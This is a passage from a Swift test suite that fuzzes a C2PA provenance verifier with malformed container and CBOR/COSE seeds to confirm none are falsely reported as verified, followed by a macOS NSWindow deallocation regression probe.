    v100s4AppendBE32(&bmffXLIntMax, 12)
    bmffXLIntMax.append(Data("ftyp".utf8))
    bmffXLIntMax.append(Data("mp42".utf8))
    v100s4AppendBE32(&bmffXLIntMax, 1)
    bmffXLIntMax.append(Data("uuid".utf8))
    v100s4AppendBE64(&bmffXLIntMax, UInt64(Int.max))
    bmffXLIntMax.append(Data(repeating: 0xBB, count: 24))

    var jumbXLMax = Data()
    v100s4AppendBE32(&jumbXLMax, 1)
    jumbXLMax.append(Data("jumb".utf8))
    v100s4AppendBE64(&jumbXLMax, UInt64.max)
    jumbXLMax.append(Data(repeating: 0x00, count: 24))
    let pngJumbXLMax = v100s4MakePNGWithCaBX(jumbXLMax)

    // JUMBF superbox whose inner child is an XLBox with boxLen = UInt64.max
    var innerXLMax = Data()
    v100s4AppendBE32(&innerXLMax, 1)
    innerXLMax.append(Data("jumd".utf8))
    v100s4AppendBE64(&innerXLMax, UInt64.max)
    innerXLMax.append(Data(repeating: 0x00, count: 24))
    var outerJumb = Data()
    v100s4AppendBE32(&outerJumb, UInt32(8 + innerXLMax.count))
    outerJumb.append(Data("jumb".utf8))
    outerJumb.append(innerXLMax)
    let pngInnerXLMax = v100s4MakePNGWithCaBX(outerJumb)

    // JPEG APP11 fragmented packets
    var jpegApp11 = Data([0xFF, 0xD8, 0xFF, 0xEB])
    v100s4AppendBE16(&jpegApp11, 28)
    jpegApp11.append(Data("JP".utf8))
    v100s4AppendBE16(&jpegApp11, 1)
    v100s4AppendBE32(&jpegApp11, 1)
    jpegApp11.append(jumbXLMax.prefix(18))

    // WebP C2PA RIFF chunk
    var webpC2PA = Data("RIFF".utf8)
    v100s4AppendLE32(&webpC2PA, 40)
    webpC2PA.append(Data("WEBP".utf8))
    webpC2PA.append(Data("C2PA".utf8))
    v100s4AppendLE32(&webpC2PA, UInt32(jumbXLMax.count))
    webpC2PA.append(jumbXLMax)

    var containerSeeds: [Data] = [
        Data(),
        bmffXLMax,
        bmffXLIntMax,
        pngJumbXLMax,
        pngInnerXLMax,
        jpegApp11,
        webpC2PA,
        Data(repeating: 0xFF, count: 64),
    ]

    // Direct COSE_Sign1 / CBOR / ASN.1 DER fuzz seeds
    let coseSeeds: [Data] = [
        Data(),
        Data(repeating: 0x9F, count: 64) + Data(repeating: 0xFF, count: 64), // deep indefinite CBOR array
        Data([0x5B, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF]), // u64::MAX CBOR bstr
        Data([0x3B, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF]), // Int64 overflow negative int
        Data([0xD2, 0x84, 0x43, 0xA1, 0x01, 0x26, 0xA1, 0x18, 0x21, 0x44, 0x30, 0x84, 0x7F, 0xFF, 0xF6, 0x44, 0xDE, 0xAD, 0xBE, 0xEF]),
        Data([0xD2, 0x84, 0x43, 0xA1, 0x01, 0x27, 0xA1, 0x18, 0x21, 0x48, 0x30, 0x06, 0x30, 0x00, 0x30, 0x00, 0x03, 0x00, 0xF6, 0x48, 1, 2, 3, 4, 5, 6, 7, 8]),
    ]

    var rng = V100S4DetRng(seed: 0xC2AA_2026_0005)
    for _ in 0..<30 {
        let base = containerSeeds[rng.nextInt(containerSeeds.count)]
        containerSeeds.append(rng.mutate(base, maxLen: 4096))
    }

    var falseVerifiedCount = 0
    var totalCases = 0
    let probeFile = workDir.appendingPathComponent("c2pa_fuzz.bin")

    for (idx, container) in containerSeeds.enumerated() {
        let mat = C2PACryptoVerifier.extractMaterial(fromContainerData: container)
        if let mat {
            let rep = C2PACryptoVerifier.verify(material: mat, hardBinding: .matched)
            if rep.verdict == .verified {
                falseVerifiedCount += 1
            }
        }
        if idx < 8 {
            try? container.write(to: probeFile, options: .atomic)
            let fRep = C2PACryptoVerifier.verifyFile(atPath: probeFile.path, hardBindingStatus: "mismatch")
            if fRep.verdict == .verified {
                falseVerifiedCount += 1
            }
        }
        totalCases += 1
    }

    for seed in coseSeeds {
        for iter in 0..<5 {
            let cose = (iter == 0) ? seed : rng.mutate(seed, maxLen: 1024)
            let mat = C2PAVerificationMaterial(
                claimBytes: Data("{\"dc:title\":\"fuzz\"}".utf8),
                coseSign1Bytes: cose,
                manifestLabel: "c2pa.claim"
            )
            let repMatch = C2PACryptoVerifier.verify(material: mat, hardBinding: .matched)
            let repMismatch = C2PACryptoVerifier.verify(material: mat, hardBinding: .mismatch)
            if repMatch.verdict == .verified || repMismatch.verdict == .verified {
                falseVerifiedCount += 1
            }
            if repMismatch.verdict != .tampered {
                falseVerifiedCount += 1
            }
            totalCases += 1
        }
    }

    // PEM parser malformed input check
    _ = C2PACryptoVerifier.parsePEMCertificates(Data("-----BEGIN CERTIFICATE-----\n!!!NOT_BASE64!!!\n-----END CERTIFICATE-----".utf8))
    _ = C2PACryptoVerifier.parsePEMCertificates(Data("-----BEGIN CERTIFICATE-----\nTRUNCATED".utf8))
    totalCases += 2

    let rssDelta = max(0.0, verifyCurrentProcessRssMb() - rssBefore)
    let passed = !containerSeeds.isEmpty && !coseSeeds.isEmpty && falseVerifiedCount == 0 && rssDelta < 128.0
    let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
    return E2ECaseResult(
        suite: "v100_s4",
        name: "c2pa_crypto_verifier_fuzz",
        passed: passed,
        durationMs: ms,
        detail: "cases=\(totalCases) false_verified=\(falseVerifiedCount) rss_delta_mb=\(String(format: "%.1f", rssDelta))",
        metrics: ["cases": totalCases, "false_verified": falseVerifiedCount, "rss_delta_mb": rssDelta]
    )
}

// MARK: - 6. NSWindow Close/Dealloc Weak-Reference Safety Probe (`weak_register_no_lock` Regression)

@MainActor
private final class V100S4WindowDeallocHostModel: ObservableObject {
    @Published var tick: Int = 0
}

private struct V100S4WindowDeallocHostView: View {
    @ObservedObject var model: V100S4WindowDeallocHostModel
    let ref: StageHostWindowRef

    var body: some View {
        VStack {
            Text("tick=\(model.tick)")
        }
        .frame(width: 240, height: 140)
        .background(StageHostWindowAccessor(ref: ref))
        .background(WindowChromeConfigurator())
    }
}

@MainActor
private func runV100S4WindowDeallocObserverSafetyProbe() -> E2ECaseResult {
    let t0 = CFAbsoluteTimeGetCurrent()

    var attachedOnLive = false
    var clearedOnClose = false
    var stayedNilAfterPostCloseUpdate = false
    var closedWindowDeallocated = false
    var directDeallocSurvived = false

    // Path A: Standard close() -> willCloseNotification -> SwiftUI updateNSView -> dealloc
    do {
        weak var weakWin: NSWindow? = nil
        let ref = StageHostWindowRef()
        let model = V100S4WindowDeallocHostModel()
        autoreleasepool {
            let win = NSWindow(
                contentRect: NSRect(x: -5000, y: -5000, width: 260, height: 160),
                styleMask: [.titled, .closable],
                backing: .buffered,
                defer: false
            )
            win.isReleasedWhenClosed = false
            weakWin = win
            let host = NSHostingView(rootView: V100S4WindowDeallocHostView(model: model, ref: ref))
            win.contentView = host
            win.orderBack(nil)
            host.layoutSubtreeIfNeeded()
            RunLoop.main.run(until: Date(timeIntervalSinceNow: 0.02))
            attachedOnLive = (ref.window === win)

            // Trigger close notification, then force a SwiftUI updateNSView pass while contentView is still attached.
            win.close()
            RunLoop.main.run(until: Date(timeIntervalSinceNow: 0.02))
            clearedOnClose = (ref.window == nil)

            model.tick += 1
            host.layoutSubtreeIfNeeded()
            RunLoop.main.run(until: Date(timeIntervalSinceNow: 0.02))
            stayedNilAfterPostCloseUpdate = (ref.window == nil)
        }
        RunLoop.main.run(until: Date(timeIntervalSinceNow: 0.03))
        closedWindowDeallocated = (weakWin == nil) && (ref.window == nil)
    }

    // Path B: Direct dealloc WITHOUT calling close() (exercises dealloc-time focusDidChange -> updateNSView)
    do {
        weak var weakWin2: NSWindow? = nil
        let ref2 = StageHostWindowRef()
        let model2 = V100S4WindowDeallocHostModel()
        autoreleasepool {
            let win2 = NSWindow(
                contentRect: NSRect(x: -5200, y: -5200, width: 260, height: 160),
                styleMask: [.titled, .closable],
                backing: .buffered,
                defer: false
            )
            win2.isReleasedWhenClosed = false
            weakWin2 = win2
            let host2 = NSHostingView(rootView: V100S4WindowDeallocHostView(model: model2, ref: ref2))
            win2.contentView = host2
            win2.orderBack(nil)
            host2.layoutSubtreeIfNeeded()
            _ = win2.makeFirstResponder(host2)
            RunLoop.main.run(until: Date(timeIntervalSinceNow: 0.02))
            win2.orderOut(nil)
        }
        RunLoop.main.run(until: Date(timeIntervalSinceNow: 0.03))
        directDeallocSurvived = (weakWin2 == nil) && (ref2.window == nil)
    }

    let passed = attachedOnLive && clearedOnClose && stayedNilAfterPostCloseUpdate && closedWindowDeallocated && directDeallocSurvived
    let ms = (CFAbsoluteTimeGetCurrent() - t0) * 1000.0
    return E2ECaseResult(
        suite: "v100_s4",
        name: "window_dealloc_weak_observer_zero_abort",
        passed: passed,
        durationMs: ms,
        detail: "attached=\(attachedOnLive) clearedOnClose=\(clearedOnClose) postCloseNil=\(stayedNilAfterPostCloseUpdate) closedDealloc=\(closedWindowDeallocated) directDealloc=\(directDeallocSurvived)",
        metrics: [
            "attached_on_live": attachedOnLive,
            "cleared_on_close": clearedOnClose,
            "post_close_update_nil": stayedNilAfterPostCloseUpdate,
            "closed_dealloc": closedWindowDeallocated,
            "direct_dealloc": directDeallocSurvived,
        ]
    )
}
#endif
